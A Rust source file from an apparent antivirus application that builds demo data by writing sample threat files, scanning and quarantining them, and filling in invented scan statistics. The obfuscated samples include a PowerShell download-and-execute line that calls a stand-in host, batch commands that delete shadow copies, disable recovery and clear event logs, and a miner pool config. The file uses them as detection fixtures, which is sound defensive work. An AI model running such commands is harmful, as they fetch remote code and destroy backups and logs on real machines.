//! Demodaten für Screenshots und Vorführungen (`--demo`). Alles läuft über die echten Engine-Funktionen:
//! Es werden harmlose Beispieldateien erzeugt, gescannt und teilweise in die Quarantäne verschoben.

use std::sync::Arc;

use sentinel_engine::heuristics::util::{deobf, enc};
use sentinel_engine::journal::{JournalKind, now_ts};
use sentinel_engine::scanner::{ScanStatus, ScanSummary};
use sentinel_engine::types::{ScanKind, Verdict};
use sentinel_engine::{Engine, testfiles};

use crate::app::{FeedItem, ResultRow, RowState, SentinelApp};

/// Die Beispieltexte enthalten typische Schadsoftware-Befehle und liegen deshalb nur verschleiert im Programm.
macro_rules! obf_text {
    ($name:ident, $text:literal) => {
        fn $name() -> String {
            static ENCODED: [u8; $text.len()] = enc::<{ $text.len() }>($text);
            String::from_utf8(deobf(&ENCODED)).unwrap_or_default()
        }
    };
}

obf_text!(
    dropper_ps1,
    "powershell -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AA==\r\nIEX (New-Object Net.WebClient).DownloadString('http://update-check.example/a.ps1')\r\n"
);
obf_text!(cleanup_bat, "@echo off\r\nvssadmin delete shadows /all /quiet\r\nbcdedit /set {default} recoveryenabled No\r\nwevtutil cl System\r\n");
obf_text!(miner_cfg, "{\r\n  \"algo\": \"rx/0\",\r\n  \"url\": \"stratum+tcp://pool.example.org:3333\",\r\n  \"user\": \"wallet\"\r\n}\r\n");

impl SentinelApp {
    /// `alert = true`: einige Funde sind noch offen („Aktion erforderlich“); sonst sind alle behandelt.
    pub fn load_demo(&mut self, alert: bool) {
        let dir = self.paths.root().join("demo");
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::create_dir_all(&dir);
        let _ = std::fs::write(dir.join("update-helper.ps1"), dropper_ps1());
        let _ = std::fs::write(dir.join("cleanup.bat"), cleanup_bat());
        let _ = std::fs::write(dir.join("miner-config.json"), miner_cfg());
        let _ = testfiles::write_eicar(&dir.join("eicar-test.com"));
        let _ = testfiles::write_sentinel_test(&dir.join("sentinel-test.txt"));
        let _ = std::fs::write(dir.join("notizen.txt"), "Einkaufsliste: Brot, Milch, Kaffee\r\n");

        // echte Engine ohne die Datenordner-Ausnahme
        let engine = Engine::new(self.db.clone(), self.settings.clone());
        let mut detections = Vec::new();
        let mut names: Vec<_> = std::fs::read_dir(&dir).map(|r| r.flatten().map(|e| e.path()).collect()).unwrap_or_default();
        names.sort();
        for p in &names {
            detections.extend(engine.scan_file(p).detections);
        }

        let now = now_ts();
        self.journal.clear();
        let j = &self.journal;
        j.append_at(now - 9 * 86_400, JournalKind::Scan, "Vollständiger Scan abgeschlossen", "412.903 Dateien geprüft, 0 Funde");
        j.append_at(now - 4 * 86_400, JournalKind::Settings, "Hash-Liste importiert", "malwarebazaar-recent.hashes");
        j.append_at(now - 2 * 86_400, JournalKind::Scan, "Schnellscan abgeschlossen", "3.288 Dateien geprüft, 0 Funde");
        j.append_at(now - 7_300, JournalKind::Scan, "Schnellscan gestartet", "");
        for d in &detections {
            j.append_at(now - 7_200, JournalKind::Threat, format!("{} gefunden", d.name), d.display_path());
        }
        j.append_at(now - 7_195, JournalKind::Scan, "Schnellscan abgeschlossen", format!("3.482 Dateien geprüft, {} Funde", detections.len()));
        j.append_at(now - 3_700, JournalKind::Realtime, "Echtzeitschutz aktiv", "3 Ordner überwacht");

        // Ergebnisse
        let pick = |name: &str| detections.iter().position(|d| d.path.file_name().is_some_and(|n| n == name));
        self.results = detections.iter().cloned().map(|detection| ResultRow { detection, state: RowState::Pending, note: None }).collect();
        let to_quarantine: Vec<&str> = if alert {
            vec!["cleanup.bat", "miner-config.json"]
        } else {
            vec!["cleanup.bat", "miner-config.json", "update-helper.ps1", "eicar-test.com", "sentinel-test.txt"]
        };
        for name in to_quarantine {
            if let Some(i) = pick(name) {
                self.quarantine_result(i, 0.0);
            }
        }
        self.toasts.clear();
        self.scan_choice = 2;
        self.custom_paths = vec![dir.clone()];
        // Zeitstempel der Quarantäne zurückdatieren ist nicht nötig – „gerade eben“ passt zur Vorführung.
        self.q_dirty = true;

        self.stats.total_scans = 14;
        self.stats.total_files_scanned = 1_284_302;
        self.stats.total_threats = 9;
        self.stats.last_scan_ts = Some(now - 7_200);
        self.stats.last_scan_kind = Some(ScanKind::Quick);
        self.stats.last_quick_scan_ts = Some(now - 7_200);
        self.last_summary = Some(ScanSummary {
            kind: ScanKind::Quick,
            status: ScanStatus::Completed,
            files_scanned: 3_482,
            files_skipped: 12,
            bytes_scanned: 2_411_001_344,
            threats: detections.len() as u64,
            errors: 3,
            error_samples: vec![],
            duration: std::time::Duration::from_secs(48),
            started_at: now - 7_250,
            detections: detections.clone(),
        });

        let dl = std::path::PathBuf::from("C:\\Users\\Paul\\Downloads");
        for (age, name, verdict, q) in [
            (35, "setup-editor-1.4.2.exe", Verdict::Clean, false),
            (140, "urlaub-2026.zip", Verdict::Clean, false),
            (910, "rechnung-dezember.pdf", Verdict::Clean, false),
        ] {
            self.feed.push_back(FeedItem { ts: now - age, path: dl.join(name), name: None, verdict, quarantined: q });
        }
        self.feed.push_front(FeedItem {
            ts: now - 12,
            path: dl.join("update-helper.ps1"),
            name: Some("Heur.PowerShell.DownloadExec".into()),
            verdict: Verdict::Malicious,
            quarantined: true,
        });
        self.journal_dirty = true;
        self.refresh_lists();
        let _ = Arc::strong_count(&self.db);
    }
}
